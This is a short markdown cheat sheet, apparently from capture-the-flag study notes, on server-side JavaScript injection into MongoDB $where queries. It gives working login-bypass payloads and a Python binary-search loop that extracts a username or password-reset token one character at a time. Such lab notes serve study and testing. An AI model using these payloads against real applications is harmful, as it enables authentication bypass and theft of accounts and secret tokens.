# Server-Side JavaScript Injection ($where)

Scripts: `blind_js.py` and `blind_js2.py` (SSJI binary-search extractors in this folder).

When the backend builds a `$where` query by string concatenation, our input runs as JavaScript on the server:

```javascript
db.users.find({$where: 'this.username === "<user>" && this.password === "<pass>"'})
```

---

## Auth Bypass

Inject a username that makes the whole JS expression always true:

```
username = " || true || ""=="
# this.username === "" || true || ""=="" && this.password === "..."   (always true)
```

Another form is `" || ""=="` in both fields. URL-encode the payload. Note the matched user's real username is not shown, only the payload we sent.

---

## Blind Extraction

Same boolean-oracle idea, but with JavaScript string methods instead of `$regex`:

```
" || (this.username.match('^.*')) || ""==      # sanity, logs in
" || (this.username.match('^H.*')) || ""==     # first char is H
```

Automate with `charCodeAt` and a binary search over ASCII 32-127 (about 7 requests per char instead of 95). The payload wrapper is `" || ( <expr> ) || ""=="` and the oracle is True when the response shows a successful login:

```python
while username[-1] != "}":
    low, high = 32, 127
    while low <= high:
        mid = (low + high) // 2
        if oracle('this.username.startsWith("HTB{") && this.username.charCodeAt(%d) > %d' % (i, mid)):
            low = mid + 1
        elif oracle('this.username.startsWith("HTB{") && this.username.charCodeAt(%d) < %d' % (i, mid)):
            high = mid - 1
        else:
            username += chr(mid)
            break
    i += 1
```

`startsWith("HTB{")` keeps you on the right document when several exist. `blind_js.py` dumps a username this way; `blind_js2.py` does the same for a different field (a password-reset token).
